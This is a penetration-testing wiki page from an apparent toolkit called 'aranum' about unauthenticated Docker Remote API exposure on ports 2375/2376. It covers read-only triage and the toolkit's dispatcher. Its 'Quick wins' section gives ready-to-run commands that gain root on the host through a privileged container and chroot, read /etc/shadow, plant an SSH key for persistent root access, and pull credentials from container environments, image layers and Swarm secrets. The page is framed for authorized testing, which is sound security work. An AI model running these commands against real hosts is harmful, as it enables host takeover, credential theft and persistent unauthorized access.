---
service: docker
title: Docker Remote API
ports: 2375, 2376
aliases: docker-api, docker-daemon
---

# Docker Remote API — quick wins

**When you see it:** 2375/tcp open and `curl -s http://H:2375/version` returns a daemon
version document unauthenticated → **CRITICAL** exposure that warrants escalation. Do **not**
assume full daemon control from `/version` alone — some deployments independently whitelist
that endpoint. Confirm a privileged endpoint actually accepts the request first:
`curl -s http://H:2375/containers/json?all=1` (or `/images/json`, `/networks`, `/volumes`)
and validate the response is real JSON before describing the host as compromised.

> Authorized testing only. Triage is read-only; steps marked ✏️ create containers or
> modify host state — clean up (`docker -H tcp://H:2375 rm -f <id>`) afterwards.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-docker.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-docker.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `2375, 2376`.
- No `ENUM_*` environment gate variables in the dispatcher source — `OUT` and credential vars (`ENUM_USER`, `ENUM_PASS`, `ENUM_HASH`) are the only inputs.

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `curl`

### Phase catalog

- **1 / discovery** — Docker API reachability
- **2 / enumeration** — Version and endpoint checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
# Confirm unauthenticated access and get daemon version:
docker -H tcp://H:2375 version
curl -s http://H:2375/version | python3 -m json.tool

# Enumerate running containers:
docker -H tcp://H:2375 ps -a
curl -s http://H:2375/containers/json?all=1 | python3 -m json.tool

# List available images (may contain embedded creds in layers):
docker -H tcp://H:2375 images
curl -s http://H:2375/images/json | python3 -m json.tool

# Inspect running containers for env vars (DB creds, API keys):
docker -H tcp://H:2375 inspect $(docker -H tcp://H:2375 ps -q) \
  | python3 -m json.tool | grep -Ei '"env|secret|password|key|token"' -A 1
```

## Quick wins

> **Before any ✏️ write action**, validate the raw endpoint JSON yourself, not just the
> aranum `_summary.txt` counter. An error object (e.g. `{"message":"..."}`) can read as
> zero resources instead of a failed request, and the dispatcher logs only 401/403 for
> non-200 responses — "no finding" can mean auth-gated Docker, an unlisted HTTP status,
> or network unreachable, not "not Docker."

### Host root via privileged container ✏️
```sh
docker -H tcp://H:2375 run -it --rm \
  --privileged --pid=host --net=host --ipc=host \
  -v /:/host \
  alpine chroot /host /bin/sh
```
*Why:* a privileged container with `--pid=host` and `/` bind-mounted drops you into a
`chroot` of the host root as UID 0 — read `/etc/shadow`, add SSH keys,
write cron jobs, or pivot anywhere on the host.

### Minimal host escape (read /etc/shadow)
```sh
docker -H tcp://H:2375 run --rm -v /etc:/host-etc alpine cat /host-etc/shadow
```
*Why:* even without `--privileged`, bind-mounting a specific host path is enough to
read any file; grab `/root/.ssh/` for keys or `/etc/shadow` for hash cracking.

### Add SSH key for persistent access ✏️
```sh
docker -H tcp://H:2375 run --rm \
  -v /root/.ssh:/host-ssh alpine sh -c \
  "echo 'YOUR_PUBKEY' >> /host-ssh/authorized_keys && chmod 600 /host-ssh/authorized_keys"
ssh root@H
```
*Why:* writing your public key to `/root/.ssh/authorized_keys` on the host via the bind
mount gives durable SSH access without touching container internals.

### Extract secrets from image layers
```sh
# Save and inspect image filesystem for embedded secrets:
docker -H tcp://H:2375 save IMAGE:TAG | tar -xO \
  | tar -t 2>/dev/null | grep -Ei "\.env|\.pem|\.key|id_rsa|password"
# Or inspect image history for ENV instructions:
docker -H tcp://H:2375 history --no-trunc IMAGE:TAG
```
*Why:* developers frequently bake credentials into `Dockerfile` `ENV` lines or config
files added during build — these survive even if the file is later `rm`'d (it exists in
an earlier layer).

### Enumerate Docker Swarm secrets (if Swarm enabled) ✏️
```sh
docker -H tcp://H:2375 secret ls
# Secrets values are not directly readable via API — but they are mounted
# inside service containers; exec into a running service to read them:
docker -H tcp://H:2375 exec $(docker -H tcp://H:2375 ps -q | head -1) \
  ls /run/secrets/
docker -H tcp://H:2375 exec $(docker -H tcp://H:2375 ps -q | head -1) \
  cat /run/secrets/SECRET_NAME
```
*Why:* Docker Swarm secrets are mounted as plaintext files inside containers — `exec`
into any running service task to read them directly.

### TLS-enabled API (port 2376) ✏️
```sh
# server-cert validation only (self-signed-tolerant): still HTTPS, not "no TLS"
curl -sk https://H:2376/version
```
*Why:* 2376 is mutual TLS. `curl -sk` and `docker --tlsverify=false` only skip
server-certificate validation — neither supplies a client certificate, so a
properly-configured mTLS daemon will still refuse the request. If 2376 returns 401/403,
obtain an authorized client certificate/key from the engagement scope rather than trying
to bypass with `-k`.

## aranum helpers
- `aranumtoolkit/network/enum-docker.sh` — strictly read-only; never calls `docker run`.
  Pulls `/_ping`, `/version`, `/info`, `/containers/json?all=1`, `/images/json`,
  `/networks`, and `/volumes` with `curl` only (not the Docker CLI), writes per-target
  JSON artifacts plus `version.json` and `_summary.txt` under the output directory.
  `/images/json` is a metadata inventory — it does **not** inspect image layers or
  extract embedded secrets; use the image-layer `Extract secrets` recipe below for
  that. The dispatcher emits CRITICAL from `/version` alone and warns the operator to
  confirm a privileged endpoint before claiming daemon control. On any non-200 response
  it deletes `version.json` and stops for that target, logging only 401/403 explicitly.
  External tools actually executed: `curl`, `python3`, `grep`, `sed` — `docker` and
  `host` appear only in emitted guidance, not in the probe path.

A missing curl (not installed) stops the Docker dispatcher at the dependency check, emitting a skipping line and never reaching `/v2/_catalog`.


## Gotchas
- Port 2375 is plaintext HTTP; 2376 uses TLS. The daemon must be explicitly started with
  `-H tcp://0.0.0.0:2375` to listen remotely — check `ExecStart` in
  `/etc/systemd/system/docker.service` if you need to confirm the daemon config via an
  existing foothold.
- Docker Desktop on macOS/Windows does not expose 2375 remotely by default — this is a
  Linux daemon misconfiguration.
- `--privileged` + `--pid=host` is the maximum-privilege escape; on some hardened hosts
  Seccomp or AppArmor profiles may block specific syscalls even inside privileged
  containers — `chroot /host` still works for file access.
- Cleanup matters: containers created during testing must be removed (`docker rm -f ID`)
  and images deleted if pulled — leaving `alpine` or attack images on a production host
  will be noticed.
- If 2375 is filtered but the Docker socket (`/var/run/docker.sock`) is mounted into a
  container you already have access to, the same attacks apply via `docker -H
  unix:///var/run/docker.sock`.

## Sources
- HackTricks `2375,2376-pentesting-docker`; Hackviser Docker API Pentesting; VeryLazyTech
  Docker Port 2375/2376; SecureFlag Docker Privilege Escalation.

A reachable Docker API on 2375 or 2376 answers `GET /version` instantly — the dispatcher records that liveness signal (the daemon is alive and listening without TLS) before probing for a container-escape path.

<!-- rev10:capabilities:start -->
<!-- synced from enum-docker.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`
- `--timeout`
- `--write`

### External tools used

`curl`, `docker`, `host`, `python3`

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.31)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-docker.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `docker:dind`

**Wire-protocol surface:** docker:dind exposes the Docker Engine API on 2375/tcp (TLS disabled on the internal network).

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.04s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

